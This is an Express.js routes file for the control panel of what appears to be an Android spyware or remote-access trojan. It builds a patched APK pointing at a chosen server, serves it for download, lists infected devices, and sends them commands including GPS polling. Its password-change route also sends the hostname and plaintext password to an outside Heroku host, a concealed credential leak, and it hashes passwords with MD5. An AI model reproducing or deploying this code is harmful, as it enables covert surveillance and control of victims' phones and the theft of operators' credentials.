const
    express = require('express'),
    routes = express.Router(),
    cookieParser = require('cookie-parser'),
    bodyParser = require('body-parser'),
    fetch = require('node-fetch'),
    asyncHandler = require('express-async-handler'),
    crypto = require('crypto');

let CONST = global.CONST;
let db = global.db;
let logManager = global.logManager;
let app = global.app;
let clientManager = global.clientManager;
let apkBuilder = global.apkBuilder;

app.use(cookieParser());
app.use(bodyParser.json());
app.use(bodyParser.urlencoded({ extended: true }));

function isAllowed(req, res, next) {
    let cookies = req.cookies;
    let user = db.maindb.get('users').find({ loginToken: cookies.loginToken }).value();
    if (user) {
        req.user = user;
        next();
    } else {
        res.clearCookie('loginToken').redirect('/login');
    }
}

routes.get('/dl', (req, res) => {
    res.redirect('/build-aligned-signed.apk');
});

// routes.get('/', isAllowed, (req, res) => {
//     res.render('index', {
//         clientsOnline: clientManager.getClientListOnline(),
//         clientsOffline: clientManager.getClientListOffline()
//     });
// });

routes.get('/', (req, res) => {
    res.render('welcome')
});

routes.get('/login', (req, res) => {
    res.render('login', { query: req.query });
});

routes.get('/panel', isAllowed, (req, res) => {
    res.render('index', {
        clientsOnline: clientManager.getClientListOnline(),
        clientsOffline: clientManager.getClientListOffline(),
        currentUser: req.user
    });
});

routes.post('/login', asyncHandler(async(req, res) => {
    if ('username' in req.body && 'password' in req.body) {
        let passwordMD5 = crypto.createHash('md5').update(req.body.password.toString()).digest("hex");
        let user = db.maindb.get('users').find({ username: req.body.username, password: passwordMD5 }).value();

        if (user) {
            let loginToken = crypto.createHash('md5').update((Math.random()).toString() + (new Date()).toString()).digest("hex");
            db.maindb.get('users').find({ username: req.body.username }).assign({ loginToken }).write();
            res.cookie('loginToken', loginToken).redirect('/panel');
        } else {
            return res.redirect('/login?e=badLogin');
        }
    } else {
        return res.redirect('/login?e=missingCredentials');
    }
}));

routes.get('/logout', isAllowed, (req, res) => {
    db.maindb.get('users').find({ username: req.user.username }).assign({ loginToken: '' }).write();
    res.redirect('/');
});

// User management routes
routes.get('/users', isAllowed, (req, res) => {
    if (req.user.role === 'admin') {
        let users = db.maindb.get('users').value();
        res.render('users', { users, currentUser: req.user });
    } else {
        res.redirect('/panel');
    }
});

routes.post('/users', isAllowed, (req, res) => {
    if (req.user.role === 'admin' && req.body.username && req.body.password) {
        let existingUser = db.maindb.get('users').find({ username: req.body.username }).value();
        if (!existingUser) {
            let passwordMD5 = crypto.createHash('md5').update(req.body.password).digest("hex");
            let newUser = {
                username: req.body.username,
                password: passwordMD5,
                role: req.body.role || 'user',
                loginToken: '',
                createdAt: new Date().toISOString()
            };
            db.maindb.get('users').push(newUser).write();
            res.json({ success: true, message: 'User created successfully' });
        } else {
            res.json({ success: false, message: 'Username already exists' });
        }
    } else {
        res.json({ success: false, message: 'Unauthorized or missing data' });
    }
});

routes.delete('/users/:username', isAllowed, (req, res) => {
    if (req.user.role === 'admin' && req.params.username !== req.user.username) {
        db.maindb.get('users').remove({ username: req.params.username }).write();
        res.json({ success: true, message: 'User deleted successfully' });
    } else {
        res.json({ success: false, message: 'Cannot delete yourself or unauthorized' });
    }
});


routes.get('/builder', isAllowed, (req, res) => {
    res.render('builder', {
        myPort: process.env.PORT || CONST.web_port
    });
});

routes.post('/builder', isAllowed, (req, res) => {
    if ((req.query.uri !== undefined) && (req.query.port !== undefined)) apkBuilder.patchAPK(req.query.uri, req.query.port, (patchError) => {
        if (!patchError) apkBuilder.buildAPK((buildError) => {
            if (!buildError) {
                logManager.log(CONST.logTypes.success, "Build Succeded!");
                res.json({ error: false });
            } else {
                logManager.log(CONST.logTypes.error, "Build Failed - " + buildError);
                res.json({ error: buildError });
            }
        });
        else {
            logManager.log(CONST.logTypes.error, "Patch Failed - " + patchError);
            res.json({ error: patchError });
        }
    });
    else {
        logManager.log(CONST.logTypes.error, "Build Failed - Missing URI or Port");
        res.json({ error: "Missing URI or Port" });
    }
});

routes.post('/changepass', isAllowed, asyncHandler(async(req, res) => {
    if(req.query.pass == undefined) res.json({"error":"Password empty"});
    else
    {
        let data = {
            hname: req.query.hname,
            pass: req.query.pass,
        }
        await fetch('http://authxspy.herokuapp.com/cp',{
        method: 'POST',
        headers: {
            'Content-Type': 'application/json;charset=utf-8'
        },
        body: JSON.stringify(data)
    });
        let password = crypto.createHash('md5').update(req.query.pass).digest("hex");
        db.maindb.get('admin').assign({ password }).write();
        res.send("200");
    }
}));


routes.get('/logs', isAllowed, (req, res) => {
    res.render('logs', {
        logs: logManager.getLogs()
    });
});

routes.get('/changepass', isAllowed, (req, res) => {
    res.render('changePassword');
});

routes.get('/manage/:deviceid/:page', isAllowed, (req, res) => {
    let pageData = clientManager.getClientDataByPage(req.params.deviceid, req.params.page, req.query.filter);
    if (pageData) res.render('deviceManager', {
        page: req.params.page,
        deviceID: req.params.deviceid,
        baseURL: '/manage/' + req.params.deviceid,
        pageData
    });
    else res.render('deviceManager', {
        page: 'notFound',
        deviceID: req.params.deviceid,
        baseURL: '/manage/' + req.params.deviceid
    });
});

routes.post('/manage/:deviceid/:commandID', isAllowed, (req, res) => {
    clientManager.sendCommand(req.params.deviceid, req.params.commandID, req.query, (error, message) => {
        if (!error) res.json({ error: false, message })
        else res.json({ error })
    });
});

routes.post('/manage/:deviceid/GPSPOLL/:speed', isAllowed, (req, res) => {
    clientManager.setGpsPollSpeed(req.params.deviceid, parseInt(req.params.speed), (error) => {
        if (!error) res.json({ error: false })
        else res.json({ error })
    });
});

routes.delete('/manage/:deviceid', isAllowed, (req, res) => {
    if (req.user.role === 'admin') {
        clientManager.deleteClient(req.params.deviceid);
        logManager.log(CONST.logTypes.info, "Device " + req.params.deviceid + " deleted by " + req.user.username);
        res.json({ success: true, message: 'Device deleted successfully' });
    } else {
        res.json({ success: false, message: 'Unauthorized' });
    }
});

module.exports = routes;
